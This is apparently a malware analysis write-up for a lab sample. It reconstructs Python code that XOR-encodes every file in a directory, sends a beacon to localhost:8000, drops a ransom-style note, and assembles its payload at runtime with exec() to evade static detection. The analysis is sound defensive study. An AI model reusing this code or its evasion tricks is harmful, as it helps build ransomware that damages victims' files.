# Easy Track – Analysis Report

## Reconstructed Python Logic

Both `.pack` files are XOR-encoded with key `42`. Decoding reveals:

- **`variant_E_exec.spec.pack`** → identical to `variant_E_exec.spec` (the PyInstaller build spec). Confirms the encoding key.
- **`variant_E_exec.py.pack`** → the original Python source (reconstructed below).

```python
import base64  # imported but never used — red herring / obfuscation noise

# Payload is split across functions a()–e() and assembled at runtime
# to defeat static string analysis.

def assemble():
    return "".join([a(), b(), c(), d(), e()])

# --- Assembled payload ---

import os
import urllib.request

def d1(x):
    key = 42
    return bytes([b ^ key for b in x])   # XOR transform — symmetric

def g1(d):
    for n in os.listdir(d):              # walk directory
        p = os.path.join(d, n)
        if os.path.isfile(p):
            try:
                with open(p, "rb") as r:
                    data = r.read()
                t = d1(data)             # XOR-encode file contents
                with open(p + ".pack", "wb") as w:
                    w.write(t)           # write encoded copy alongside original
            except:
                pass

def g2():
    try:
        u = "http://localhost:8000/" + "chk"
        urllib.request.urlopen(u)        # C2 check-in beacon
    except:
        pass

def g3():
    try:
        with open("README_PROCESSED.txt", "w") as f:
            f.write("Your files have been processed.")  # ransom note
    except:
        pass

def z():                                 # dead code / decoy
    alpha = [i * 3 for i in range(10)]
    beta = sum(alpha)
    if beta == -1:
        print("never happens")

# Entry point
payload = assemble()
z()
namespace = {}
exec(payload, namespace)   # dynamic execution to evade static analysis
namespace["g1"](".")
namespace["g2"]()
namespace["g3"]()
```

---

## Explanation of Functionality

| Step | What happens |
|------|-------------|
| 1 | Script is packed as a PyInstaller executable (`variant_E_exec`) |
| 2 | At runtime, the payload is **assembled from string fragments** to avoid static detection |
| 3 | `exec()` compiles and runs the assembled payload in an isolated namespace |
| 4 | `g1(".")` walks the current directory and XOR-encodes every file, appending `.pack` |
| 5 | `g2()` makes an HTTP GET to `http://localhost:8000/chk` — a C2 check-in beacon |
| 6 | `g3()` writes a ransom note: `README_PROCESSED.txt` |

---

## Key Observations

- **Encoding:** Single-byte XOR with key `42` — trivially reversible by applying the same operation a second time.
- **Obfuscation technique:** The payload is split into fragments (`a()`–`e()`), assembled at runtime via `exec()` to defeat static analysis tools and AV signatures.
- **`import base64`** is a red herring — it is imported but never used, intended to mislead analysis.
- **Dead code** in `z()` adds noise without affecting execution.
- **No persistence mechanism** — this is a single-shot file encryptor, not a persistent implant.
- **C2 is localhost** — indicates this is a demo/lab sample rather than a real-world deployment.

---

## File Operations

| Function | Operation |
|----------|-----------|
| `g1(d)` | Reads every file in directory `d`, XOR-encodes its bytes, writes result to `<filename>.pack` |
| `g3()` | Creates `README_PROCESSED.txt` with the message `"Your files have been processed."` |

## Transformations

| Function | Description |
|----------|-------------|
| `d1(x)` | Byte-by-byte XOR with key `42`. Symmetric — apply twice to recover the original. |

## Network Behaviour

| Function | Description |
|----------|-------------|
| `g2()` | HTTP GET to `http://localhost:8000/chk`. Silent on failure. Acts as a C2 beacon / execution confirmation ping. |
